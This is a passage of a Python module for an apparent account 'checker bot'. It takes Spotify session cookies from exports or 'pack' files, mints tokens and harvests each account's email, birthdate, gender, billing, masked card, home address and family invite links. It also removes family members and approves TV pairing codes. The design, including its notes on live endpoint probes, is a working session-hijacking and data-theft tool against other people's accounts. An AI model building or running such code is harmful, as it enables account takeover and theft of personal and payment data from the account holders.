"""Spotify session checker + Premium capture for the checker bot
(requests-only, no browser).

The user sends a Spotify cookie export; the bot validates the
session and returns the full capture (email, display name, country,
Premium/Free, followers). Pattern mirrors maxtv.py.

Technique — from public sources, verified live with dummy requests
(2026-12-07, no real cookie was available):
  - Token exchange: the web player mints an access token from the
    `sp_dc` cookie (valid ~1 year or until logout; `sp_key` is the
    second cookie the spotify-token library uses). Endpoint:
      GET https://open.spotify.com/api/token
          ?reason=transport&productType=web-player
      with the sp_dc/sp_key cookies on open.spotify.com.
    Response: {"clientId", "accessToken",
    "accessTokenExpirationTimestampMs", "isAnonymous"}.
    isAnonymous=false means a logged-in user session; without
    sp_dc the endpoint returns an anonymous token (useless for
    capture). yt-dlp uses the older alias
    GET https://open.spotify.com/get_access_token (same response).
  - Capture: GET https://api.spotify.com/v1/me with
    "Authorization: Bearer <accessToken>" returns id, display_name,
    email, country, product ("premium"/"free"/"open"),
    followers.total, explicit_content, images, href, uri,
    external_urls.

Enrichment (live sessions only — dead sessions cost no extra
calls):
  - Product state: GET https://spclient.wg.spotify.com/
    melody/v1/product_state with the web-player Bearer token and
    header app-platform: WebPlayer. Flat body: product,
    catalogue, country, on_demand, preferred_locale,
    selected_language. Endpoint PROVEN to exist: GET without a
    token returns HTTP 401 with an empty body.
  - Account overview page: GET https://www.spotify.com/us/
    account/overview/ with the full cookie jar (sp_t etc.).
    The plan NAME (Premium Family/Duo/Individual/Student),
    next billing and payment live here, not in /v1/me.
    Plan name is read from the __NEXT_DATA__ PlanCard props
    "planName" FIRST (verified live 2026-12-07: the page's
    <span data-testid="plan-name-title"> gives the TRUNCATED
    name "Individual" while the PlanCard props carry the full
    "Premium Individual"), then the span, then the legacy
    <h3 class="product-name"> (per the public
    GooogIe/Spotify-Login-API script). Next billing (amount +
    date) and payment (brand + masked last 4 + expiry) come
    from the PlanCard props "description" ("Your next bill is
    for €8.99 on 1/6/2027.") and "subDescription" ("Visa ***
    1942 | 05/31"), with labelled-text fallbacks. The page
    carries NO email and NO displayName anywhere (verified
    live 2026-12-07 — no email-like strings in the HTML), so
    those are never extracted here. The page's __NEXT_DATA__
    also carries props.username (the account's user ID).
    A www-alive session whose sp_dc is dead (token mint HTTP
    400, so /v1/me never runs) still gets a real plan: the
    overview plan NAME is mapped to plan/product
    (Individual/Duo/Family/Student or "Premium…" -> Premium;
    "Spotify Free"/"Free" -> Free) in fetch_spotify_capture.
  - Profile API (www cookies only — the /v1/me fallback):
    GET https://www.spotify.com/api/account-settings/v1/profile
    with the www cookie jar (sp_t). PROVEN LIVE 2026-12-07:
    returns {"profile": {"email", "gender": "MALE"|"FEMALE"|
    "NEUTRAL"|"PREFER_NOT_TO_SAY"|"OTHER", "birthdate":
    "YYYY-MM-DD", "country": "CY", "third_party_email": bool,
    "username": str}, ...}. This is the ONLY www route that
    exposes email, gender and birthdate when the sp_dc token
    route is dead (the overview page carries NO email or
    displayName anywhere). It fills email/country/username
    only when /v1/me did not, and gender/birthdate always
    (/v1/me never carries them). Found in the profile page's
    JS chunks (accountSettingsClient.getProfile).
  - Family page: GET https://www.spotify.com/us/account/
    family/ (duo: .../account/duo/) with the cookie jar. The
    page itself is client-side rendered — its __NEXT_DATA__
    carries only planName — and it embeds an iframe to the
    home-hub app (src built by the page's JS: {base}/{market}/
    family/home-hub/?e=p). The home-hub page's __NEXT_DATA__
    is the REAL family data source (props.pageProps.homeHubData:
    members with id + name + username + country + isMaster +
    isLoggedInUser, inviteToken, address, homeId, maxCapacity,
    userCountry) and it also carries props.csrfToken. The
    family invite link is built from the token:
    https://www.spotify.com/family/join/invite/<token>/
    (duo: .../duo/invite/<token>/). The account holder's role
    (Owner/Member) is the role of the member with isLoggedInUser
    True. Free slots = maxCapacity - len(members). PROVEN LIVE
    2026-12-07 on a Premium Family account (4 members, 2 free
    slots of 6). The old home-hub API
    (www.spotify.com/<locale>/home-hub/api/v1/family/home/) is
    DEAD (404 HTML), and /api/account-settings/v1/family and
    similar candidates are dead too — the home-hub PAGE is the
    endpoint. Only fetched for Family/Duo plans.
  - Remove member (owner action): DELETE
    https://www.spotify.com/api/family/remove-member/
    {memberId}/ with an x-csrf-token header (initial token from
    the home-hub page's props.csrfToken; the server rotates it
    in the x-csrf-token response header — a 401 means retry
    once with the fresh token). PROVEN LIVE 2026-12-07: a
    DELETE with a fake member ID returns HTTP 200 {} with
    x-csrf-valid: true (idempotent no-op — the 4 real members
    were still there afterwards); without the token it returns
    401. clear_family_members removes every member except the
    logged-in account (owner only) and re-reads the plan so the
    result reports the real free slots + invite link.
  - Payment-methods page: GET https://www.spotify.com/us/
    account/payment-methods/ — its __NEXT_DATA__ carries
    subscriptionsResult.subscriptions[0] (productName,
    addonNames, billingSubtitle, paymentMethod, billingType,
    isCancelled). PROVEN LIVE 2026-12-07. isCancelled +
    billingType are the new fields; the payment method only
    fills in when the overview did not provide one.
  - LIVENESS GATE (2026-12-07 fix): the www.spotify.com
    session is the ground truth for "this account works", NOT
    the token endpoint. PROVEN LIVE: a pack file whose
    sp_dc is rejected by /api/token with HTTP 400
    "Unauthorized request" still renders the overview page
    LOGGED IN as that user (plan "Spotify Free") — and the
    same 400 comes back from the VPS (different network, no
    sandbox proxy), so it is Spotify refusing the sp_dc, not
    an infra block. The sp_dc cookie can be dead/rotated while
    the www session (sp_t) is still alive. So: a session is
    alive when the overview page is logged in, even when the
    token endpoint refuses the cookie; the token route is
    still tried for every www-alive session (it enriches the
    capture with /v1/me + product_state + family) and as a
    fallback when the overview page is a login page.
  - The family capture IS proven live now (2026-12-07): the
    home-hub page's __NEXT_DATA__ was read live on a Premium
    Family account and carries members, invite token, address
    and slots (see the Family paragraph above). The legacy
    family/duo page parsing (_parse_family_html) is kept only
    as a fallback for older page structures — its __NEXT_DATA__
    carries only planName on the current page.
  - The old home-hub API (www.spotify.com/<locale>/home-hub/
    api/v1/family/home/) is DEAD: every variant returns the
    generic 404 HTML page now, so it is not used.
  - The old /api/account/overview endpoint is also gone (404
    page).

Live probe evidence (dummy/empty requests, no real session):
  - GET open.spotify.com/api/token (no cookies) -> 400 JSON
    {"error": {"code": 400, "message": "Unauthorized request",
    "extra": {"_notes": "Usage of this endpoint is not permitted
    under the Spotify Developer Terms..."}}} — the route is real
    and refuses anonymous requests with structured JSON.
  - GET open.spotify.com/get_access_token -> 403 "URL Blocked"
    (Error 54113, proxy block page) from this sandbox: the egress
    proxy blocks that exact path. It is the FALLBACK here, because
    /api/token is reachable and returns structured JSON. If the
    bot ever runs somewhere that proxy is absent, the fallback
    may work there.
  - GET api.spotify.com/v1/me (no/dummy Bearer) -> 401 JSON
    {"error": {"status": 401, "message":
    "Missing/invalid/expired access token"}} — route proven.
  - POST accounts.spotify.com/oauth2/device/authorize with a dummy
    client_id -> 400 {"error": "invalid_client"} — route proven,
    and it confirms a valid (allowlisted TV-app) client_id is
    required.

Pair / TV activation — IMPLEMENTED via requests (2026-12-07):
  - The user-side approval (entering the code) IS a public
    API after all: spotify.com/pair redirects to a Next.js
    "pin-pair" app (accounts.spotify.com/en/link/v1?flow_ctx=...,
    logged-in session) whose JS calls, with the session's
    CSRF token (initialToken from __NEXT_DATA__) and the
    flow_ctx query:
      POST https://accounts.spotify.com/pair/api/code
          {"code": "XXXXXX"}   (6 chars, uppercase)
      -> {"result": "ok" | "pairing_accounts" | "expired" |
          "invalid" | "error"}  (codeInfo on "ok", members on
          "pairing_accounts")
      POST https://accounts.spotify.com/pair/api/resolve
          {"code": ...} or {"code": ..., "selection": ...}
      -> {"result": "ok" | "invalid_selection" | ...}
      POST https://accounts.spotify.com/pair/api/v2/set-code-cookie
          {"code": ...}  (best-effort, sets the browser cookie)
    Headers: Content-Type: application/json + X-CSRF-Token.
    PROVEN LIVE with dummy codes (no live code was burned):
    POST /pair/api/code {"code": "000000"} with the CSRF
    token + flow_ctx -> HTTP 200 {"result": "invalid"};
    /pair/api/resolve {"code": "000000"} -> 200
    {"result": "invalid"}; /pair/api/code without the CSRF
    token -> HTTP 400 empty body (the token is required).
    The device flow itself (POST oauth2/device/authorize)
    still needs an allowlisted TV-app client_id — but the bot
    does not need it: the TV already generated the code with
    its own client_id, and the bot only approves it.
    Live end-to-end activation with a REAL TV code is
    UNPROVEN — no live code was burned to test it. The
    /spotifytv command reports the real endpoint result, so a
    failure is reported honestly, never faked.
  - The old claim "no public pair-code endpoint" is superseded
    by the probes above; pair_activation_status() now reports
    supported=True with the live-unproven caveat.

Cookie/token VALUES are never printed, logged, or stored; only
cookie names and coarse facts (has sp_dc?, anonymous?) are used.
"""

from __future__ import annotations

import json
import re
import requests

import proxyconf  # noqa: E402  (central proxy config + fallback)
import classify
import uiformat

SPOTIFY_TIMEOUT = 12

TOKEN_URLS = (
    "https://open.spotify.com/api/token",
    "https://open.spotify.com/get_access_token",
)
TOKEN_QUERY = {"reason": "transport", "productType": "web-player"}
ME_URL = "https://api.spotify.com/v1/me"

# Enrichment endpoints (see "Enrichment" in the module docstring).
# product_state is the web player's flat per-account object
# (product/country/locale); the account pages are the only place
# the plan NAME (Premium Family/Duo/Individual/Student), next
# billing, payment, and the family invite link + address live.
PRODUCT_STATE_URL = \
    "https://spclient.wg.spotify.com/melody/v1/product_state"
OVERVIEW_URL = "https://www.spotify.com/us/account/overview/"
FAMILY_URL = "https://www.spotify.com/us/account/family/"
DUO_URL = "https://www.spotify.com/us/account/duo/"

# Home-hub app (PROVEN LIVE 2026-12-07): the family/duo account
# page is an iframe to this app — the family page itself is
# client-side rendered and its __NEXT_DATA__ carries only
# planName. The home-hub page's __NEXT_DATA__ carries the real
# family data (props.pageProps.homeHubData: members with id +
# name + username + country + isMaster + isLoggedInUser,
# inviteToken, address, homeId, maxCapacity, userCountry) AND
# the CSRF token (props.csrfToken) for the remove-member API.
# The iframe src is built by the family page's JS (module
# 65022): {base}/{market}/family/home-hub/?e=p.
HOME_HUB_URL = "https://www.spotify.com/us/family/home-hub/?e=p"
HOME_HUB_DUO_URL = "https://www.spotify.com/us/duo/home-hub/?e=p"
# Remove-member API (from the home-hub app's JS, module 77097):
# DELETE /api/family/remove-member/{memberId}/ with an
# x-csrf-token header. The server rotates the token in the
# x-csrf-token response header — a 401 means "retry once with
# the fresh token" (mirrors the app's fetchWithToken wrapper).
# PROVEN LIVE 2026-12-07: DELETE with a fake member ID returns
# HTTP 200 {} with x-csrf-valid: true (idempotent no-op — the
# 4 real members were still there afterwards); DELETE without
# the token returns 401.
REMOVE_MEMBER_URL = \
    "https://www.spotify.com/api/family/remove-member/%s/"
# Payment-methods page (PROVEN LIVE 2026-12-07): its
# __NEXT_DATA__ carries subscriptionsResult.subscriptions[0]
# (productName, addonNames, billingSubtitle, paymentMethod
# {title, label}, billingType, isCancelled).
PAYMENT_METHODS_URL = \
    "https://www.spotify.com/us/account/payment-methods/"

# Account-settings apps API (PROVEN LIVE 2026-12-07): GET
# returns {"has_samsung_account": bool, "client_info":
# [{client_id, name, description}], "managed_accounts": [...]} —
# the third-party apps connected to the account. client_id values
# are public OAuth client IDs of the apps, but only name +
# description are kept (never the id).
APPS_URL = \
    "https://www.spotify.com/api/account-settings/v1/apps"

# Notifications page (PROVEN LIVE 2026-12-07): its
# __NEXT_DATA__ pageProps.locale (e.g. "en_US") is the
# account's notification locale.
NOTIFICATIONS_URL = \
    "https://www.spotify.com/us/account/notifications/"

# Account-settings profile API (www cookies only — the /v1/me
# fallback when the sp_dc token route is dead; see the module
# docstring). GET returns {"profile": {email, gender,
# birthdate, country, third_party_email, username}, ...}.
PROFILE_URL = \
    "https://www.spotify.com/api/account-settings/v1/profile"
GENDER_MAP = {"MALE": "Male", "FEMALE": "Female",
              "NEUTRAL": "Neutral",
              "PREFER_NOT_TO_SAY": "Prefer not to say",
              "OTHER": "Other"}

# TV / device pairing (pin-pair app). The pair page redirects
# spotify.com/pair -> accounts.spotify.com/en/link/v1?flow_ctx=
# ...; the code is checked, resolved and the code cookie set
# against these endpoints (see the module docstring).
PAIR_PAGE_URL = "https://www.spotify.com/pair"
PAIR_API_BASE = "https://accounts.spotify.com/pair"
PAIR_CODE_URL = PAIR_API_BASE + "/api/code"
PAIR_RESOLVE_URL = PAIR_API_BASE + "/api/resolve"
PAIR_VERIFY_URL = PAIR_API_BASE + "/api/verify-selection"
PAIR_SET_COOKIE_URL = PAIR_API_BASE + "/api/v2/set-code-cookie"

# Invite links seen in the wild (also present in the user's own
# pack invite files): spotify.com/family/join/invite/<token>/
# and spotify.com/duo/invite/<token>/.
_INVITE_RE = re.compile(
    r"https://www\.spotify\.com/(?:[a-z]{2}/)?"
    r"(?:family/join/invite|duo/invite)/[A-Za-z0-9]+/?")

USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
              "AppleWebKit/537.36 (KHTML, like Gecko) "
              "Chrome/120.0.0.0 Safari/537.36")

# Cookies that carry a Spotify web session. sp_dc is required;
# sp_key is used by the spotify-token flow and sent when present.
REQUIRED_COOKIES = ("sp_dc",)
OPTIONAL_COOKIES = ("sp_key",)

_CODE_RE = re.compile(r"(?<!\w)([A-Za-z0-9]{6})(?!\w)")
_NAME_RE = re.compile(r"^[A-Za-z0-9_\-.]+$")


def extract_spotify_code(text):
    """A 6-char pair code in a message, or None.

    Spotify pair codes are exactly 6 alphanumerics — the pair
    page's input is length 6 and uppercases what is typed.
    Prefer the first 6-char token containing a digit (so "code
    483920" yields 483920, not "code"); fall back to the first
    6-char token.
    """
    if not text:
        return None
    tokens = _CODE_RE.findall(text.strip())
    for tok in tokens:
        if any(ch.isdigit() for ch in tok):
            return tok.upper()
    return tokens[0].upper() if tokens else None


def pair_activation_status():
    """Why pair/TV activation is available via requests — and
    its one caveat.

    Returns {"supported": True, "reason", "detail"} so the
    caller can surface the honest answer: the pair-code flow
    (spotify.com/pair -> POST /pair/api/code -> /pair/api/resolve)
    was proven live with dummy codes (a dummy code returns
    {"result": "invalid"}), but the end-to-end link with a REAL
    TV code has not been tested yet — no live code was burned.
    submit_spotify_pair_code reports the real endpoint result.
    """
    return {
        "supported": True,
        "reason": "requests pair-code flow",
        "detail": (
            "TV pairing works via requests: GET spotify.com/pair "
            "(flow_ctx + CSRF token), POST "
            "accounts.spotify.com/pair/api/code {code} — a dummy "
            "code returns {\"result\": \"invalid\"} (proven live "
            "2026-12-07). On \"ok\" the code is resolved with "
            "POST /pair/api/resolve {code}. Live end-to-end "
            "activation with a real TV code has not been tested "
            "yet — send a code via /spotifytv and the bot reports "
            "the real result."),
    }


# ---------------------------------------------------------------- cookies
def _regex_fallback(text):
    """Last-resort scan of free text for sp_dc / sp_key.

    Finds "sp_dc=<value>" / "sp_dc <value>" / "sp_dc: <value>"
    anywhere in the text (e.g. a cookie buried in pasted prose).
    Values are long base64url-ish strings; require >= 10 chars
    so short garbage never matches.
    """
    found = {}
    for name in ("sp_dc", "sp_key"):
        m = re.search(r"%s\s*[=:\s]\s*([A-Za-z0-9_\-+/=]{10,})"
                      % re.escape(name), text or "")
        if m:
            found[name] = m.group(1).strip().strip("\"'")
    return found


def _json_cookies(obj):
    """Extract {name: value} from a parsed JSON cookie export."""
    out = {}
    if isinstance(obj, dict):
        for key in ("cookies", "data", "items", "list"):
            if isinstance(obj.get(key), list):
                obj = obj[key]
                break
    if isinstance(obj, list):
        for item in obj:
            if not isinstance(item, dict):
                continue
            name = str(item.get("name") or "").strip()
            value = str(item.get("value") or item.get("val") or "").strip()
            if name and value:
                out[name] = value
    return out


def parse_spotify_cookies_text(text):
    """Smart parse of a Spotify cookie export, however messy.

    Accepts, in one input, any mix of:
      - Netscape tab-separated lines (7 fields), with or without
        the "# Netscape HTTP Cookie File" header and "#HttpOnly_"
        domain prefixes; space-separated lines are handled too.
      - JSON cookie arrays (Cookie-Editor / EditThisCookie) or a
        dict with a cookies/data/items/list key.
      - Raw Cookie header strings ("name=value; name=value").
      - Bare "name=value" lines, and free text with cookies
        embedded anywhere (regex fallback for sp_dc/sp_key).
    Tolerates blank lines, comment/garbage lines, extra
    whitespace, CRLF, BOM, duplicate names (last value wins) and
    cookies scattered out of order. Never raises on malformed
    input — garbage yields {} (or whatever could be salvaged).
    Returns {name: value}. Callers must never print values.
    """
    if not text:
        return {}
    if isinstance(text, (bytes, bytearray)):
        text = bytes(text).decode("utf-8", errors="replace")
    text = text.lstrip("\ufeff")
    stripped = text.strip()
    cookies = {}
    # JSON export? (array, or dict wrapping a cookie list)
    if stripped.startswith("[") or stripped.startswith("{"):
        try:
            cookies.update(_json_cookies(json.loads(stripped)))
        except Exception:
            cookies = {}
        if cookies:
            cookies.update(_regex_fallback(text))
            return cookies
    for raw in text.splitlines():
        line = raw.strip().lstrip("\ufeff")
        if not line:
            continue
        if line.startswith("#") and not line.startswith("#HttpOnly_"):
            continue  # Netscape header / comment lines
        line = re.sub(r"^#HttpOnly_", "", line)
        # Netscape-style: domain flag path flag expiry name value
        parts = line.split("\t")
        if len(parts) < 7:
            parts = line.split()
        if len(parts) >= 7:
            name = parts[5].strip()
            value = parts[6].strip()
            if name and value:
                cookies[name] = value
            continue
        # "name=value" or "name=value; ..." (raw header / bare line)
        if "=" in line:
            chunk = line.split(";", 1)[0]
            name, _, value = chunk.partition("=")
            name, value = name.strip(), value.strip().strip("\"'")
            if name and _NAME_RE.match(name) and value \
                    and "://" not in value:
                cookies[name] = value
    # Last resort: sp_dc/sp_key buried in free text.
    for name, value in _regex_fallback(text).items():
        cookies.setdefault(name, value)
    return cookies


def parse_spotify_cookies_bytes(data):
    """Parse uploaded bytes into {name: value}."""
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    return parse_spotify_cookies_text(text)


def validate_cookies(cookies):
    """(ok, message): is there a usable Spotify session cookie?"""
    for req in REQUIRED_COOKIES:
        if not (cookies or {}).get(req):
            return False, "Missing required cookie: %s" % req
    return True, "ok"


def spotify_capture(cookies):
    """Full capture available WITHOUT the Spotify API.

    Everything here comes from the export itself; API fields stay
    None/"—" until a live token + /v1/me call fills them in.
    """
    return {
        "email": None,
        "display_name": None,
        "user_id": None,
        "country": None,
        "plan": None,
        "plan_detail": None,
        "product": None,
        "subscription": None,
        "account_id": None,
        "status": None,
        "followers": None,
        "explicit_content": None,
        "images": 0,
        "profile_url": None,
        "spotify_uri": None,
        "href": None,
        "has_session_cookie": bool((cookies or {}).get("sp_dc")),
        "www_alive": False,
        "token_anonymous": None,
        "token_expires_ms": None,
        # product_state (spclient melody/v1/product_state)
        "product_state_product": None,
        "catalogue": None,
        "on_demand": None,
        "preferred_locale": None,
        "selected_language": None,
        # account overview page (plan NAME, billing, payment)
        "plan_name": None,
        "next_billing": None,
        "billing_amount": None,
        "payment_method": None,
        # account-settings profile API (email, gender,
        # birthdate, country — the /v1/me fallback)
        "gender": None,
        "birthdate": None,
        "email_collected": None,
        "password_required_on_email_change": None,
        # connected apps (account-settings apps API)
        "connected_apps": None,
        "connected_apps_detailed": None,
        "has_samsung_account": None,
        "managed_accounts": None,
        # subscription track id (payment-methods page)
        "subscription_track_id": None,
        # notification locale (notifications page)
        "notification_locale": None,
        # family / duo pages (only for Family/Duo plans)
        "family_invite_link": None,
        "family_address": None,
        "family_members": None,
        "family_members_detailed": None,
        "family_role": None,
        "family_slots_used": None,
        "family_slots_total": None,
        "family_free_slots": None,
        "duo_invite_link": None,
        "duo_address": None,
    }


# ---------------------------------------------------------------- HTTP
def _default_request(cookies, method, url, payload=None):
    """One Spotify API call. Returns {"status", "json"|None,
    "text", "error"|None, "url", "headers"}. Cookies are sent as
    a jar (the token endpoints read sp_dc/sp_key from them); a
    Bearer token is passed in ``payload`` as {"bearer": token}
    for /v1/me and product_state. Extra headers go in ``payload``
    as {"headers": {...}} (product_state needs
    app-platform: WebPlayer); a JSON body goes in ``payload`` as
    {"json": {...}} (the pair-code POSTs). For www.spotify.com
    pages the same jar is sent (sp_t etc.) and the HTML body is
    returned in "text"; "url" is the final URL after redirects
    (the pair page redirects to .../en/link/v1?flow_ctx=...);
    "headers" carries the response headers (the remove-member
    API rotates the x-csrf-token there).
    """
    bearer = None
    extra_headers = {}
    json_body = None
    if isinstance(payload, dict):
        bearer = payload.get("bearer")
        if isinstance(payload.get("headers"), dict):
            extra_headers = payload["headers"]
        if "json" in payload:
            json_body = payload["json"]
    headers = {
        "accept": "application/json",
        "user-agent": USER_AGENT,
        "referer": "https://open.spotify.com/",
    }
    if bearer:
        headers["authorization"] = "Bearer %s" % bearer
    headers.update(extra_headers)
    # Session cookies never ride a scraped free proxy (untrusted
    # operator can steal them; dead pool proxies also made the TV
    # pair flow crawl — proven live 2026-12-08). Only the user's
    # own CHECKER_PROXY is used; otherwise direct.
    _info = proxyconf.get_proxy_info()
    _proxies = _info.get("proxies") if _info.get("source") == "env" \
        else {}
    session = proxyconf.make_session(_proxies)
    for name, value in (cookies or {}).items():
        try:
            session.cookies.set(name, value, domain=".spotify.com")
        except Exception:
            pass
    try:
        if method == "GET" and "get_access_token" in url \
                or method == "GET" and "/api/token" in url:
            resp = session.get(url, headers=headers,
                               params=TOKEN_QUERY,
                               timeout=SPOTIFY_TIMEOUT)
        else:
            resp = session.request(method, url, headers=headers,
                                   json=json_body,
                                   timeout=SPOTIFY_TIMEOUT)
    except Exception as exc:  # noqa: BLE001 - never crash the loop
        return {"status": None, "json": None, "text": "",
                "error": type(exc).__name__, "url": url,
                "headers": {}}
    data = None
    ctype = resp.headers.get("Content-Type", "")
    if "json" in ctype:
        try:
            data = resp.json()
        except Exception:
            data = None
    if data is None and (resp.text or "").lstrip().startswith(("{", "[")):
        # Some Spotify endpoints (e.g. the account-settings
        # profile API) return a JSON body with a non-JSON
        # Content-Type; parse it anyway instead of dropping it.
        try:
            data = resp.json()
        except Exception:
            data = None
    return {"status": resp.status_code, "json": data,
            "text": resp.text or "", "error": None,
            "url": getattr(resp, "url", url) or url,
            # Response headers are returned so callers can read
            # the rotating x-csrf-token (remove-member API).
            "headers": dict(resp.headers)}


def _token_from_body(body):
    """(token, expires_ms, anonymous) from a token response body."""
    body = body or {}
    token = body.get("accessToken") or body.get("access_token") or ""
    expires = body.get("accessTokenExpirationTimestampMs") \
        or body.get("expires_in")
    anonymous = body.get("isAnonymous")
    return token, expires, anonymous


def exchange_token(cookies, request_fn=None):
    """Mint a web-player access token from the sp_dc cookie.

    Tries /api/token first, then /get_access_token. Returns
    {"ok", "token", "expires_ms", "anonymous", "verdict",
    "detail"}. Verdicts: "ok" | "cookie_expired" | "blocked" |
    "failed". A 403 "URL Blocked" page (sandbox egress proxy) on
    ONE url only skips that url — it never overwrites an auth
    verdict another url already gave (a blocked fallback is not
    proof the cookie is dead). "blocked" is returned only when
    NO url produced a usable verdict (all urls blocked, or the
    primary blocked before any auth verdict). The token itself
    is returned only for the caller's immediate API calls,
    never for printing/logging.
    """
    req = request_fn or _default_request
    last_detail = ""
    auth_detail = ""
    saw_blocked = False
    for url in TOKEN_URLS:
        try:
            resp = req(cookies, "GET", url, None)
        except Exception as exc:  # noqa: BLE001
            last_detail = "request failed: %s" % type(exc).__name__
            continue
        if resp.get("error"):
            last_detail = "request failed: %s" % resp["error"]
            continue
        status = resp.get("status")
        body = resp.get("json") or {}
        text = resp.get("text") or ""
        if status == 403 and "URL Blocked" in text:
            # Infra/proxy block on THIS url only — remember it and
            # try the next url. Never return here: the primary
            # endpoint may already have rejected the cookie (400),
            # and that auth verdict is the real answer.
            saw_blocked = True
            last_detail = ("token endpoint blocked here (HTTP 403 "
                           "URL Blocked) — proxy/infra block")
            continue
        if status == 200:
            token, expires, anonymous = _token_from_body(body)
            if token:
                return {"ok": True, "token": token,
                        "expires_ms": expires,
                        "anonymous": anonymous,
                        "verdict": "ok",
                        "detail": "token minted"}
            # 200 but no token: the endpoint would not mint one
            # for this session — usable evidence the cookie is
            # dead, so it counts as an auth verdict, not a block.
            auth_detail = ("token endpoint answered 200 but issued "
                           "no access token — cookie likely expired")
            last_detail = auth_detail
            continue
        if status in (400, 401):
            # Auth rejection on this URL — try the next one before
            # concluding the cookie is dead (the two endpoints
            # refuse anonymous requests in different ways).
            err = (body.get("error") or {})
            msg = err.get("message") if isinstance(err, dict) \
                else str(err)
            auth_detail = ("cookie rejected (HTTP %s%s)"
                           % (status, (": %s" % msg) if msg else ""))
            last_detail = auth_detail
            continue
        last_detail = "token endpoint returned HTTP %s" % status
    if auth_detail:
        return {"ok": False, "token": "", "expires_ms": None,
                "anonymous": None, "verdict": "cookie_expired",
                "detail": auth_detail}
    if saw_blocked:
        return {"ok": False, "token": "", "expires_ms": None,
                "anonymous": None, "verdict": "blocked",
                "detail": "token endpoint blocked here (HTTP 403 "
                          "URL Blocked) — proxy/infra block, not "
                          "proof the cookie is dead"}
    return {"ok": False, "token": "", "expires_ms": None,
            "anonymous": None, "verdict": "failed",
            "detail": last_detail or "token exchange failed"}


def _parse_me(body):
    """Capture fields from a GET /v1/me 200 body.

    The Web API returns: id, display_name, email, country,
    product ("premium"/"free"/"open"), followers.total,
    explicit_content, images, href, uri, external_urls.
    Plan name / next billing / payment are NOT in this body —
    they live on the account-overview web page, not in /v1/me.
    """
    body = body or {}
    out = {}
    if body.get("id"):
        out["user_id"] = body["id"]
        out["account_id"] = body["id"]
    if body.get("display_name"):
        out["display_name"] = body["display_name"]
    if body.get("email"):
        out["email"] = body["email"]
    if body.get("country"):
        out["country"] = body["country"]
    if body.get("href"):
        out["href"] = body["href"]
    if body.get("uri"):
        out["spotify_uri"] = body["uri"]
    external = body.get("external_urls") or {}
    if isinstance(external, dict) and external.get("spotify"):
        out["profile_url"] = external["spotify"]
    elif body.get("id"):
        out["profile_url"] = ("https://open.spotify.com/user/"
                              "%s" % body["id"])
    product = body.get("product")
    if product:
        out["product"] = product
        out["plan"] = {"premium": "Premium", "free": "Free",
                       "open": "Free"}.get(str(product).lower(),
                                           str(product))
        out["plan_detail"] = str(product)
    followers = body.get("followers") or {}
    if isinstance(followers.get("total"), int):
        out["followers"] = followers["total"]
    explicit = body.get("explicit_content") or {}
    if "filter_enabled" in explicit:
        out["explicit_content"] = explicit.get("filter_enabled")
    if isinstance(body.get("images"), list):
        out["images"] = len(body["images"])
    return out


def plan_name_to_plan_product(plan_name):
    """(plan, product) from an overview plan NAME.

    Names containing Individual/Duo/Family/Student, or starting
    with "Premium", are Premium (product "premium"); "Spotify
    Free" / "Free" is Free (product "free"). Anything else
    (unknown / missing name) maps to (None, None) — the plan
    stays unknown rather than guessed. This is what lets a
    www-alive session whose sp_dc is dead (so /v1/me never
    runs) still report a real plan from the overview page.
    """
    name = (plan_name or "").strip()
    if not name:
        return None, None
    low = name.lower()
    if "free" in low:
        return "Free", "free"
    if low.startswith("premium") or any(
            key in low for key in ("individual", "duo", "family",
                                   "student")):
        return "Premium", "premium"
    return None, None


def _apply_plan_name_mapping(capture):
    """Fill plan/product from plan_name when /v1/me did not.

    Only fills when plan/product are still unset — /v1/me's
    product is authoritative and is never overwritten here.
    """
    capture = capture or {}
    if capture.get("plan") or capture.get("product"):
        return
    plan, product = plan_name_to_plan_product(
        capture.get("plan_name"))
    if plan:
        capture["plan"] = plan
    if product:
        capture["product"] = product


def next_billing_display(account):
    """Combined next-billing display: date + amount, or either.

    Returns "1/6/2027 (€8.99)" when both are known, the one
    that is known otherwise, None when neither is known (the
    caller renders "—" for that). Never raises.
    """
    account = account or {}
    date = (account.get("next_billing") or "").strip()
    amount = (account.get("billing_amount") or "").strip()
    if date and amount:
        return "%s (%s)" % (date, amount)
    return date or amount or None


def family_free_slots_display(account):
    """Free slots as "5/6" (free/total) — the user's format.

    Returns None when used/total are not both known. Never
    raises.
    """
    account = account or {}
    total = account.get("family_slots_total")
    used = account.get("family_slots_used")
    if isinstance(total, int) and isinstance(used, int) \
            and total >= 0 and used >= 0:
        return "%d/%d" % (total - used, total)
    return None


def format_family_members(account):
    """Members as one line each: name + user ID, owner marked.

    Returns a multi-line string ("👑 Cassia (You) — <id>") or
    None when no member detail is known. The logged-in member
    is marked "(You)" (the user's example shape). Falls back to
    the plain name list when only names were parsed. Never raises.
    """
    account = account or {}
    detailed = account.get("family_members_detailed") or []
    lines = []
    for member in detailed:
        if not isinstance(member, dict):
            continue
        name = member.get("name")
        if not name:
            continue
        uid = member.get("user_id") or ""
        role = str(member.get("role") or "").lower()
        owner = role in ("owner", "plan_owner", "planowner")
        display = "%s%s" % ("👑 " if owner else "", name)
        if member.get("is_logged_in_user"):
            display += " (You)"
        if uid:
            lines.append("%s — %s" % (display, uid))
        else:
            lines.append(display)
    if lines:
        return "\n".join(lines)
    names = account.get("family_members") or []
    if names:
        return "\n".join(str(n) for n in names)
    return None


# ---------------------------------------------------------------- profile API
def _parse_profile(body):
    """email/gender/birthdate/country/username from the
    account-settings profile API body.

    The body is {"profile": {"email", "gender", "birthdate",
    "country", "third_party_email", "username"}, "options",
    "legal"}. Gender enums map to display words. Never raises.
    """
    profile = (body or {}).get("profile") or {}
    if not isinstance(profile, dict):
        return {}
    out = {}
    email = profile.get("email")
    if isinstance(email, str) and email.strip():
        out["email"] = email.strip()
    username = profile.get("username")
    if isinstance(username, str) and username.strip():
        out["user_id"] = username.strip()
    country = profile.get("country")
    if isinstance(country, str) and country.strip():
        out["country"] = country.strip().upper()
    gender = profile.get("gender")
    if isinstance(gender, str) and gender.strip():
        out["gender"] = GENDER_MAP.get(gender.strip().upper(),
                                       gender.strip())
    birthdate = profile.get("birthdate")
    if isinstance(birthdate, str) and re.match(
            r"^\d{4}-\d{2}-\d{2}$", birthdate.strip()):
        out["birthdate"] = birthdate.strip()
    if isinstance(profile.get("third_party_email"), bool):
        out["third_party_email"] = profile["third_party_email"]
    options = (body or {}).get("options") or {}
